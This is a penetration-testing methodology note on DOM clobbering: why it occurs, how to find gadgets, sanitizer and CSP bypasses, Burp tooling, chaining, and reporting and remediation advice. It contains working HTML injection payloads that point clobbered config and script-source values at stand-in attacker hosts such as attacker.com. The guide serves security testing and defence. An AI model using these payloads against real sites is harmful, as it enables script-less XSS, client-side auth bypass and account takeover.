# DOM Clobbering

## Overview
DOM Clobbering is a markup-only technique: by injecting HTML with crafted `id`/`name` attributes, an attacker creates DOM elements that **shadow** (clobber) JavaScript global variables and properties. It turns HTML-injection (where `<script>` is blocked by sanitizers/CSP) into script-less exploitation — commonly escalating to DOM XSS or logic bypass.

---

## Why It Happens
- The browser auto-creates global references for elements with `id`/`name` (`window.foo`, `document.foo`)
- JS code reads a config/global (`window.config`, `app.url`) that it assumes is script-defined, but an injected element can define it instead
- HTML sanitizers (even DOMPurify in some configs) allow `id`/`name` attributes while stripping `<script>`
- Code uses `document.getElementById`-adjacent implicit globals or checks `if (window.x)` without validating type

---

## Testing Mindset
- You can't inject `<script>`, but you **can** inject tags with `id`/`name` → clobber a variable the app trusts.
- Find a JS "gadget": a global/property the code reads and feeds into a sink (`innerHTML`, script `src`, `location`, a config URL).
- `<a>`, `<img>`, `<form>`, `<iframe>`, and nested `id`/`name` collections let you build strings and even nested properties (`a[b]`).
- Pair with a sanitizer that permits `id`/`name` — then it's script-less DOM XSS.

---

## Where To Test
- Any HTML injection point filtered by a sanitizer (comments, bios, rich text, markdown)
- Pages whose JS reads `window.*`/`document.*` config before using it
- Script loaders, analytics configs, "default URL" settings read from globals
- CSP-protected pages (clobbering needs no inline script)
- Legacy code using implicit globals

---

## Testing Methodology

### Step 1 — Find a Gadget in the JS
- Read the app's JS for patterns like:
```js
var url = window.CONFIG && window.CONFIG.url;        // clobberable
el.innerHTML = window.template;                       // sink
script.src = settings.cdn;                            // sink
if (window.isAdmin) { ... }                           // logic gadget
```

### Step 2 — Clobber a Simple Global
- Inject an element whose `id`/`name` matches the variable:
```html
<a id="CONFIG" href="https://attacker.com">
```
Now `window.CONFIG` is the anchor; `window.CONFIG` toString → the href in many contexts.

### Step 3 — Clobber Nested Properties
- Use grouped `id`s or a form to build `a.b`:
```html
<a id="CONFIG"><a id="CONFIG" name="url" href="https://attacker.com/x">
```
or
```html
<form id="app"><input name="url" value="https://attacker.com"></form>
```
so `app.url` resolves to attacker data.

### Step 4 — Reach a Sink (DOM XSS)
- If the clobbered value flows to `script.src`, `innerHTML`, or `location`, point it at a payload:
```html
<a id="defaultAvatar" href="cid:" name="src" >   <!-- clobbers an img/script src gadget -->
```
- Use `href`/`value` to carry `javascript:`/`data:` or an attacker URL depending on the sink.

### Step 5 — Logic / Auth Gadgets
- Clobber a boolean-ish global (`window.isAdmin`, `window.debug`) — an injected element is **truthy**, flipping client-side gates.

---

## Filter / WAF / Validation Bypass

DOM Clobbering *is* a sanitizer/CSP bypass; these extend it when the sanitizer tightens.

- **Sanitizer allows `id`/`name`**: the core bypass — no `<script>` needed, defeats many HTML filters and `script-src` CSP.
- **DOMPurify-permitted tags**: `<a>`, `<form>`, `<img>`, `<iframe>`, `<template>` with `id`/`name` survive default configs; chain nested ids for `a.b`.
- **`name` vs `id`**: if one attribute is stripped, the other often still clobbers; forms expose child controls by `name`.
- **Collection indexing**: multiple same-`id` elements form an `HTMLCollection` you index to build structured values.
- **`document.cookie`/`location` shadowing** quirks in older engines.
- **Combine with postMessage/CSP bypass**: clobber a nonce/trusted-source config to defeat CSP (a 2024 Top-10 technique chained DOM clobbering + postMessage + CSP bypass).
- **Encoding in attribute values**: carry the payload in `href`/`value`/`action` where the sanitizer doesn't inspect URL schemes.

---

## Practical Test Cases
- `<a id="CONFIG" href="//attacker">` then check `window.CONFIG` in console
- Nested: `<a id="app"><a id="app" name="url" href="//attacker">` → `app.url`
- Form gadget: `<form id="settings"><input name="cdn" value="//attacker/x.js"></form>`
- Clobber `window.isAdmin` with any `id="isAdmin"` element (truthy)
- Chain into `script.src`/`innerHTML` sink for DOM XSS under CSP

---

## Burp Suite Testing
- **DOM Invader**: has DOM-clobbering detection — it enumerates clobberable sources and flags gadgets.
- **Repeater/Proxy**: deliver the HTML-injection payload and inspect DOM in the browser.
- Review JS in **Sources**/bundles for `window.*`/property reads used in sinks.

---

## Automation Ideas
- DOM Invader (primary) for source/gadget discovery.
- Grep JS for `window.<name>` / `document.<name>` reads feeding `innerHTML`/`src`/`location`.
- Known-gadget catalogs (e.g. research collections) to test against popular libraries.

---

## Common Developer Mistakes
- Allowing `id`/`name` attributes through an HTML sanitizer
- Reading config/flags from `window.*`/`document.*` without type checks
- Assuming "no `<script>` = safe" under CSP
- Using truthy checks (`if (window.x)`) on clobberable globals

---

## Real Bug Bounty Scenarios
- **Script-less DOM XSS**: sanitized comment injects an `id`/`name` element clobbering a config URL used as `script.src`.
- **CSP bypass chain**: DOM clobbering + postMessage controls a trusted source → XSS despite strict CSP (2024 research).
- **Client-side auth bypass**: clobbering `window.isAdmin`/feature flags unlocks hidden UI/actions.
- **Open redirect / SSRF-lite**: clobbered default URL redirects or drives a client request.

---

## Chaining Opportunities
- **Clobbering + DOM XSS**: the main escalation when `<script>` is blocked.
- **Clobbering + CSP bypass**: control a nonce/allowed source.
- **Clobbering + prototype pollution**: two markup/JS primitives combined for a gadget.
- **Clobbering + logic bypass**: flip client gates feeding server trust.

---

## Reporting Notes
- **Impact**: show the clobbered value reaching a sink (XSS) or flipping a security-relevant check — not just "variable clobbered".
- **Evidence**: the injected markup, the clobbered global in console, and the sink firing.
- **Severity**: P1–P2 when it yields DOM XSS/ATO under CSP; P3 for logic-only bypass.
- **Remediation**: strip `id`/`name` in the sanitizer (or use a strict allowlist), read config from closures/`data-*` with type checks, don't trust `window.*` globals.

---

## References
- [PortSwigger — DOM clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering)
- [HTML5 Security Cheatsheet / research gadgets](https://github.com/cure53/HTTPLeaks)
- [PortSwigger Top 10 2024 (DOM clobbering + postMessage + CSP)](https://portswigger.net/research/top-10-web-hacking-techniques-of-2024)
- [PayloadsAllTheThings — XSS / DOM](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
